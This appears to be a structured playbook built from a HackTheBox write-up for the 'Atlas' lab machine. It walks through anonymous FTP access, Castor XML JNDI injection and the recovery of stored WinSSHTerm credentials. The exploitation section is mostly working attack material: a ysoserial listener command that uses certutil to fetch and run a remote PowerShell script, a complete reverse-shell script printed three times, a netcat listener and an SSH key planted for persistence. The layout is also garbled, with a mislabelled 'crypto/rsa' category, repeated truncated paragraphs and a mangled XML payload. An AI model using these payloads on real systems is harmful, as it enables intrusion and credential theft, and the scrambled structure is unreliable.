# Atlas - HackTheBox Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D45AD42D3F40ABD`
> Repository: hax1ng/machines
> Original path: Atlas/Atlas_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Atlas/Atlas_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Anonymous FTP leaks a Java Spring Boot application that uses a vulnerable XML parser (Castor XML 1.4.1). We exploit xsi:type polymorphism to trigger JNDI injection, get a reverse shell as john, then find WinSSHTerm with stored encrypted administrator SSH credentials. After decompiling the .NET binary, reversing its obfuscated encryption scheme, and cracking the master password, we decrypt the admin password and SSH in as administrator.

## Concept

Reproduce the documented solution for Atlas - HackTheBox Writeup and recover the flag.

## Objective

Reproduce the documented solution for Atlas - HackTheBox Writeup and recover the flag.

## Prerequisites

- nmap, ftp, curl ysoserial (Java deserialization framework) Java 11 (required for gadget chain) ILSpy / ilspycmd (.NET decompiler) Python 3 + pycryptodome (custom decryption script) sshpass, sftp

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 9/9 snippets parsed; none executed.

## Indicators

- Nmap
- FTP - Anonymous Access
- FTP - Anonymous Access (command 2)
- Source Code Analysis

## Tools

nmap, curl, netcat, python, file, john, pycryptodome

## Phases

### analysis: Nmap

Key ports: 21 - FTP (FileZilla ftpd 1.7.2) - Anonymous login allowed 22 - OpenSSH for Windows 9.5 3389 - RDP 8080 - Apache Tomcat

```bash
nmap -sC -sV -p-
```

### analysis: FTP - Anonymous Access

Two files available: atlas-pilot-1.0.0-SNAPSHOT.jar - A Spring Boot application atlas_generator.zip - The application's source code Download both:

```bash
ftp 
# Login: anonymous / (blank)
```

### analysis: FTP - Anonymous Access (command 2)

Two files available: atlas-pilot-1.0.0-SNAPSHOT.jar - A Spring Boot application atlas_generator.zip - The application's source code Download both:

```bash
get atlas-pilot-1.0.0-SNAPSHOT.jar
get atlas_generator.zip
```

### exploitation: Source Code Analysis

Unzip the source and look at what we're dealing with: The interesting bits: pom.xml reveals vulnerable dependencies: castor-xml 1.4.1 (old XML deserializer) commons-beanutils 1.9.2 commons-collections 3.2.1 These are classic Java deserialization gadget libraries. FileUploadController.java accepts XML file uploads at a POST endpoint. Client.java uses Unmarshaller without a mapping file -- this is the vulnerability. Without a mapping file, Castor XML trusts xsi:type attributes in the XML, letting

```bash
unzip atlas_generator.zip
```

**Expected:** reveals vulnerable dependencies: castor-xml 1.

### exploitation: Building the Exploit

Step 1: Create the malicious XML payload The trick here: PropertyPathFactoryBean and SimpleJndiBeanFactory are Spring classes that will make an outbound RMI connection to our server when the XML is parsed. Step 2: Start the ysoserial JRMP listener This is important -- you must use Java 11 (not 17+) because newer Java versions block TemplatesImpl access which breaks the gadget chain. First, create a PowerShell reverse shell script (rev.ps1): We need a two-stage approach because the target has str

Documented artifact:

  
    rmi://:1099/exploit
    foo
    
      rmi://:1099/exploit
    
  
  Test
  test@test.com
  1234567890
  test
  a
  b
  c
  x
  y
  z
  test
  test
  test

**Expected:** $client = New-Object System.Net.Sockets.TCPClient("",8000)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)
$sendback = (iex $data 2>&1 | Out-String )
$sendback2 = $sendback + "PS " + (pwd).Path + "> "
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
$stream.Write($sendbyte,0,$sendbyte.Length)
$stream.Flush()}
$client.Close()

### exploitation: Building the Exploit (command 2)

Step 1: Create the malicious XML payload The trick here: PropertyPathFactoryBean and SimpleJndiBeanFactory are Spring classes that will make an outbound RMI connection to our server when the XML is parsed. Step 2: Start the ysoserial JRMP listener This is important -- you must use Java 11 (not 17+) because newer Java versions block TemplatesImpl access which breaks the gadget chain. First, create a PowerShell reverse shell script (rev.ps1): We need a two-stage approach because the target has str

```bash
/usr/lib/jvm/java-11-openjdk-amd64/bin/java -cp ysoserial-all.jar \
  ysoserial.exploit.JRMPListener 1099 CommonsBeanutils1 \
  "cmd.exe /c certutil -urlcache -split -f http://:8000/rev.ps1 C:/Users/Public/rev.ps1 && powershell.exe -ep bypass -f C:/Users/Public/rev.ps1"
```

**Expected:** $client = New-Object System.Net.Sockets.TCPClient("",8000)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)
$sendback = (iex $data 2>&1 | Out-String )
$sendback2 = $sendback + "PS " + (pwd).Path + "> "
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
$stream.Write($sendbyte,0,$sendbyte.Length)
$stream.Flush()}
$client.Close()

### exploitation: Building the Exploit (command 3)

Step 1: Create the malicious XML payload The trick here: PropertyPathFactoryBean and SimpleJndiBeanFactory are Spring classes that will make an outbound RMI connection to our server when the XML is parsed. Step 2: Start the ysoserial JRMP listener This is important -- you must use Java 11 (not 17+) because newer Java versions block TemplatesImpl access which breaks the gadget chain. First, create a PowerShell reverse shell script (rev.ps1): We need a two-stage approach because the target has str

```bash
# Terminal 1: Host rev.ps1
python3 -m http.server 8000

# Terminal 2: Catch the reverse shell (after rev.ps1 is downloaded)
# Kill the HTTP server and start a netcat listener on the same port
ncat -lvnp 8000
```

**Expected:** $client = New-Object System.Net.Sockets.TCPClient("",8000)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)
$sendback = (iex $data 2>&1 | Out-String )
$sendback2 = $sendback + "PS " + (pwd).Path + "> "
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
$stream.Write($sendbyte,0,$sendbyte.Length)
$stream.Flush()}
$client.Close()

### flag_recovery: User Flag

REDACTED

**Expected:** type C:\Users\John\Desktop\user.txt

### analysis: Setting Up Persistent Access

Before diving deeper, let's get proper SSH access (way more stable than a reverse shell): Now you can SSH in directly:

```bash
# On your machine, generate a key if you don't have one
ssh-keygen -t rsa

# On the target shell
mkdir C:\Users\John\.ssh
echo "YOUR_PUBLIC_KEY" > C:\Users\John\.ssh\authorized_keys
```

### analysis: Setting Up Persistent Access (command 2)

Before diving deeper, let's get proper SSH access (way more stable than a reverse shell): Now you can SSH in directly:

```bash
ssh john@
```

### analysis: Finding WinSSHTerm Credentials

Digging through John's files, we find WinSSHTerm (an SSH client) in the Downloads folder: The interesting files: config\connections.xml - Contains saved SSH connections config\key - Encryption key file WinSSHTerm.exe - The main binary (.NET) connections.xml reveals a saved connection: The administrator's SSH password is right there -- encrypted. Time for some reverse engineering.

Documented artifact:

**Expected:** C:\Users\John\Downloads\WinSSHTerm\

### analysis: Downloading the Files

Via SFTP (since we have SSH access):

```bash
sftp john@
get "C:/Users/John/Downloads/WinSSHTerm/config/key"
get "C:/Users/John/Downloads/WinSSHTerm/WinSSHTerm.exe"
```

## Lessons Learned

- Castor XML without mapping files is dangerous - The xsi:type polymorphism lets attackers instantiate arbitrary classes, similar to other Java deserialization bugs.
- Always use strict mapping files.
- Java version matters for exploitation - Java 17+ blocks internal module access (TemplatesImpl), so ysoserial gadgets need Java 11.
- Keep older JDKs around for pentesting.
- Firewall evasion - When standard reverse shell ports are blocked, test what ports the target can reach outbound.
- In this case, only port 8000 worked, and we had to use a two-stage payload (certutil download + execute).

## Source

- Repository: `hax1ng/machines`
- Path: `Atlas/Atlas_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Atlas/Atlas_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
